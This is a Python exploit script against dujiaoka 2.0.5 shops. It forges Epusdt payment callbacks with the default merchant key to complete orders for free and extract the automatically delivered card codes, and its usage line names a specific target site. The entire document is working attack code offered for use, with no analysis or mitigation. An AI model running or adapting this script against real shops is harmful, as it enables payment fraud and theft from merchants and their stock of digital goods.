#!/usr/bin/env python3
# dujiaoka 2.0.5 Epusdt 默认密钥回调伪造 -> 零元完成订单/触发自动发卡
# 用法: python3 epusdt_forge.py https://www.faka88.shop 26 23 1
import sys,re,hashlib,subprocess,time
BASE=sys.argv[1].rstrip('/'); GID=sys.argv[2]; PAYWAY=sys.argv[3]; QTY=sys.argv[4]
KEY='API密钥'   # install.sql 默认 merchant_id
UA="Mozilla/5.0"
def curl(args): return subprocess.run(["curl","-sk","--noproxy","*","-A",UA]+args,capture_output=True,text=True).stdout
# 1) 取商品单价
h=curl([f"{BASE}/buy/{GID}"])
price=re.search(r'价格[：:]\s*\$?([\d.]+)',h)
unit=float(price.group(1)) if price else 0.0
# 2) 建单
email=f"forge{int(time.time())}@mailinator.com"
hdr=subprocess.run(["curl","-sk","--noproxy","*","-A",UA,"-D","-","-o","/dev/null","-X","POST",f"{BASE}/create-order","-H","Content-Type: application/x-www-form-urlencoded","--data",f"gid={GID}&id={GID}&email={email}&by_amount={QTY}&payway={PAYWAY}"],capture_output=True,text=True).stdout
m=re.search(r'(?im)^location:\s*(\S+)',hdr)
if not m: print("[-] create-order failed:",hdr[:200]); sys.exit(1)
sn=re.search(r'[A-Z0-9]{16}',m.group(1)).group(0); print("[+] order_sn",sn)
# 3) 签名 + 伪造回调
amount=f"{unit*int(QTY):.2f}"; trade="2026"+str(int(time.time()))+"0001"
sig=hashlib.md5(f"amount={amount}&order_id={sn}&trade_id={trade}API密钥".encode()).hexdigest()
r=curl(["-X","POST",f"{BASE}/pay/epusdt/notify_url","-H","Content-Type: application/x-www-form-urlencoded","--data",f"amount={amount}&order_id={sn}&trade_id={trade}&signature={sig}"]).strip()
print("[+] notify ->",r[:20])
# 4) 验证
d=curl([f"{BASE}/detail-order-sn/{sn}"])
import html as H
lines=[l.strip() for l in re.findall(r'<textarea[^>]*>(.*?)</textarea>',d,re.S) for l in H.unescape(l[0]).splitlines() if l.strip()]
print("[+] status:", (re.search(r'订单状态[：:]\s*([^<\s]+)',d) or ['','?'])[1] if re.search(r'订单状态',d) else '?')
print("[+] card lines:",len(lines)); print('\n'.join(lines[:10]))